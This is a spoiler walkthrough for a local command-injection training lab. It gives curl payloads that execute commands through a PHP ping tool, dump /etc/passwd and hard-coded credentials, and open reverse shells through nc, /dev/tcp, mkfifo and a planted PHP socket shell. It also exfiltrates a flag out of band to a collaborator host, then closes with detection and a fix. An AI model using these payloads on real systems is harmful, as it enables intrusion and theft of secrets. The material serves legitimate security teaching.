# Lab 01 — Full Walkthrough (SPOILERS)

Complete solution for every mission. Try the lab first; this is the answer key
and the "why". Commands assume the Docker setup (target on
`http://127.0.0.1:8088`, collaborator on `http://127.0.0.1:9001`). In no-Docker
mode, replace `/var/www/flags/...` with the local path the start script prints.

---

## 0. Recon

Browse to `http://127.0.0.1:8088`. Three tools shell out to `ping`:

- **Network Diagnostics** `/diagnostics.php` — reads `?host=` (GET)
- **Bulk Host Check** `/tools.php` — reads `host` (POST)
- **Service Monitor** `/healthcheck.php` — reads `target`, shows only up/down (blind)

A normal request behaves like a ping tool:

```bash
curl -s 'http://127.0.0.1:8088/diagnostics.php?host=127.0.0.1'
```

The sink (from `app/diagnostics.php`):

```php
$output = shell_exec("ping -c 4 " . $_GET['host']);
```

Your input is concatenated into a shell command. Shell metacharacters you can
abuse: `;` (run next command), `|`, `&&`, `||`, `$(...)`, `` `...` ``, newline.

---

## 1. GET-based RCE → `flag1`

Confirm execution exactly like the lecture (`8.8.8.8; id`):

```bash
curl -s 'http://127.0.0.1:8088/diagnostics.php?host=8.8.8.8;%20id' | sed -n 's/.*\(uid=[^<]*\).*/\1/p'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

You are **www-data** — the web server's service account. Now read the flag that
lives outside the web root:

```bash
curl -s --data-urlencode 'host=8.8.8.8; cat /var/www/flags/flag1_rce.txt' \
     'http://127.0.0.1:8088/diagnostics.php' -G
```
> Using `-G` + `--data-urlencode` lets curl encode the payload for you instead of
> hand-encoding spaces/`;`.

**`AWPL{g3t_b4s3d_rc3_v1a_p1ng_t00l}`**

Other useful reads (the lecture does `cat /etc/passwd`):
```
host=8.8.8.8; cat /etc/passwd
host=8.8.8.8; id; hostname; pwd
```

---

## 2. Loot the source → `flag2`

`config.php` is in the web root, but `curl .../config.php` returns nothing — PHP
**executes** it, it doesn't serve the source. Read the file off disk via RCE:

```bash
curl -s -G 'http://127.0.0.1:8088/diagnostics.php' \
     --data-urlencode 'host=8.8.8.8; cat /var/www/html/config.php'
```

You recover the hard-coded DB password (`Sup3rS3cr3t-DB-P@ss-2024`), an API token,
and the flag in the comment:

**`AWPL{n3v3r_h4rdc0d3_cr3ds_1n_s0urc3}`**

Lesson: RCE instantly becomes **secret disclosure**. Anything the web user can read
(`config.php`, `.env`, SSH keys, cloud metadata) is now yours.

---

## 3. POST-based RCE → `flag3`

`/tools.php` ignores the query string and only reads the POST body — so you can't
do it from the URL bar. Use `curl -d`, the form, or Burp/ZAP:

```bash
curl -s 'http://127.0.0.1:8088/tools.php' \
     --data-urlencode 'host=8.8.8.8; cat /var/www/flags/flag3_post.txt'
```

**`AWPL{p0st_p4r4ms_g3t_1nj3ct3d_t00}`**

Same bug, different delivery. In Burp: catch the POST request, change the `host`
parameter, replay.

---

## 4. Reverse shell → `flag4`

Single commands are tedious. Get an interactive shell.

**Step 1 — listener on your host (the "attacker"):**
```bash
nc -lvp 1337
```

**Step 2 — fire the payload** (Docker: the container reaches your host as
`host.docker.internal`):
```bash
curl -s -G 'http://127.0.0.1:8088/diagnostics.php' \
     --data-urlencode 'host=8.8.8.8; nc host.docker.internal 1337 -e /bin/bash'
```
> The container ships `netcat-traditional`, so `nc -e` works just like the lecture's
> `nc attacker.local 1337 -e /bin/bash`. No-Docker mode: use your own IP / `127.0.0.1`.
>
> If `nc -e` is ever unavailable, use the classic alternatives:
> ```
> ; bash -c 'bash -i >& /dev/tcp/host.docker.internal/1337 0>&1'
> ; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc host.docker.internal 1337 >/tmp/f
> ```

**Step 3 — in the caught shell:**
```
id            # uid=33(www-data) — a real foothold, not a one-shot command
cat /opt/noc/flag4_revshell.txt
```

**`AWPL{www_d4t4_r3v3rs3_sh3ll_p0pp3d}`**

**Why the shell feels "naked"** (lecture question): it's **not a login shell** — no
prompt, no tab-completion, no `$PATH`, errors swallowed. Upgrade to a proper PTY:
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# then: export TERM=xterm; Ctrl-Z; stty raw -echo; fg; enter
```

---

## 5. Blind RCE + out-of-band exfil → `flag5`

`/healthcheck.php` only prints Online/Offline — you never see output. Prove
execution by forcing a **callback** to the collaborator, and smuggle the flag in
the request (the lecture does this with `interactsh` / `oast.fun` + DNS; we use a
local HTTP collaborator so it works fully offline).

**Fire it** (note `target`, POST):
```bash
curl -s 'http://127.0.0.1:8088/healthcheck.php' \
     --data-urlencode 'target=127.0.0.1; curl http://collaborator:9001/?d=$(cat /var/www/flags/flag5_blind.txt | base64 -w0)'
```
> `collaborator` resolves inside the lab's Docker network. From the host you'd use
> `http://127.0.0.1:9001` — but the *target* calls it by service name.

**Read the callback:**
```bash
docker compose logs collaborator | tail -3
# [...] GET /?d=QVdQTHtibDFuZF9yYzNfMF91dF8wZl9iNG5kXzN4ZjFsfQo=
```

**Decode** (the lecture uses CyberChef's *From Base64*; CLI equivalent):
```bash
echo 'QVdQTHtibDFuZF9yYzNfMF91dF8wZl9iNG5kXzN4ZjFsfQo=' | base64 -d
```

**`AWPL{bl1nd_rc3_0ut_0f_b4nd_3xf1l}`**

Blind-detection payloads worth trying (no exfil, just proof): `; sleep 5` (time-based),
`; curl http://collaborator:9001/pinged-from-$(whoami)`.

---

## 6. Socket reverse shell (no `nc -e`) → `flag6`

Mission 4 relied on `netcat` *with* the `-e` flag. The stock OpenBSD `nc` shipped
on most modern targets has **no `-e`**, so the lecture's second reverse-shell lab
("Reverse Shell: sockets") uses a payload that opens the socket itself — `msfvenom
-p php/reverse_php` — dropped into the web root and triggered over HTTP.

Here you plant it through the RCE you already have (the web root is writable by
`www-data`).

**Step 1 — listener:**
```bash
nc -lvp 1338
```

**Step 2 — write a PHP socket shell to the web root** (pure PHP, no `nc`):
```bash
curl -s -G 'http://127.0.0.1:8088/diagnostics.php' --data-urlencode \
 'host=8.8.8.8; echo "<?php \$s=fsockopen(\"host.docker.internal\",1338);\$p=proc_open(\"/bin/sh -i\",array(0=>\$s,1=>\$s,2=>\$s),\$pipes);?>" > /var/www/html/update.php'
```
> With Metasploit instead of the echo:
> ```bash
> msfvenom -p php/reverse_php LHOST=host.docker.internal LPORT=1338 -f raw > update.php
> # then upload/plant update.php into the web root via the same RCE
> ```

**Step 3 — trigger it over HTTP** (the shell now runs inside the PHP worker):
```bash
curl -s http://127.0.0.1:8088/update.php
```

**Step 4 — in the caught shell:**
```
id                               # still www-data
cat /opt/noc/flag6_socket.txt
```

**`AWPL{s0ck3t_sh3ll_1ns1d3_th3_php_w0rk3r}`**

**The point (lecture slides 50–54):** this shell needs no `netcat` on the target and
no `-e`. Because the socket is opened by PHP itself, it behaves differently under
`ps` than the Mission-4 `sh -c … nc -e` tree — but **both** reveal themselves the
same way:
```bash
netstat -n | grep ESTABLISHED      # the connect-back TCP session to :1338 / :1337
# ss -tnp  also works
```
That established socket is the artefact that survives when a `ps afx` snapshot
misses the shell. Clean up: `rm /var/www/html/update.php` (the slides rename the
dropped file to `.ori`).

---

## 7. Blue-team / detection

```bash
docker compose exec web bash

tail -n20 /var/log/apache2/access.log
#  ...the GET payload (cat /etc/passwd etc.) is URL-encoded but plainly visible

ps afx
#  sh -c ping -c 4 8.8.8.8;nc host.docker.internal 1337 -e /bin/bash
#    \_ bash                      <-- the attacker's live process tree

netstat -n | grep ESTABLISHED
#  the reverse-shell TCP session to :1337
```

- `ps afx` is a **real-time snapshot** — it shows the attacker's commands while they
  run, but once a short command finishes (or the shell detaches) it's gone.
- The **access log** persists the GET/POST payloads after the fact.
- The **established socket** (netstat) betrays a reverse shell that `ps` may miss.
- POST payloads do **not** appear in the access log body — only the URL does — which
  is exactly why attackers (and the lecture) move from GET to POST.

---

## 8. Remediation

Compare `app/diagnostics.php` (vulnerable) with `fixed/diagnostics.php` (hardened):

```php
// VULNERABLE
$output = shell_exec("ping -c 4 " . $_GET['host']);

// FIXED — validate (allow-list) + escape + fixed template, defense in depth
if (!is_valid_target($host)) { /* reject */ }
$output = shell_exec('ping -c 4 -- ' . escapeshellarg($host) . ' 2>&1');
```

Re-run every payload above against the fixed page: `8.8.8.8; id` is rejected as
"not a valid IP address or hostname", and even if it slipped past validation,
`escapeshellarg()` turns `; id` into a single literal argument that `ping` just
fails to resolve. Best of all: for a ping feature you don't need a shell at all —
call `ping` via `proc_open()` with an argument array, or use a native ICMP library.
